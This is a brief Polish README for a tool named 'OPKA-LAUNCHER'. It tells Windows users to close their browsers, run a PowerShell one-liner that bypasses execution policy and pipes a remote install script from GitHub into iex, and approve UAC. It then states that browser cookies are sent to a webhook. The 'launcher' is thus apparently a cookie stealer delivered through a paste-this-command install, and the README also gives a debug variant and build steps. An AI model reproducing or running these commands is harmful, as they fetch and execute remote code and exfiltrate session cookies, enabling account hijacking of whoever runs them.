# OPKA-LAUNCHER

Windows. Zamknij przeglądarki, zalogowany użytkownik, zwykły PowerShell (**nie** jako administrator):

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://raw.githubusercontent.com/wj8n/OPKA-LAUNCHER/main/install.ps1 | iex"
```

Zatwierdź UAC. Ciasteczka trafiają na webhook.

Debug (widoczna konsola):

```powershell
$env:RL_SHOWCONSOLE='1'
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://raw.githubusercontent.com/wj8n/OPKA-LAUNCHER/main/install.ps1 | iex"
```

Wersja `.exe` (bez Pythona, bez okna): `.\build.ps1`, plik w `dist/`.
Release buduje się tagiem: `git tag v1.0 && git push --tags`.
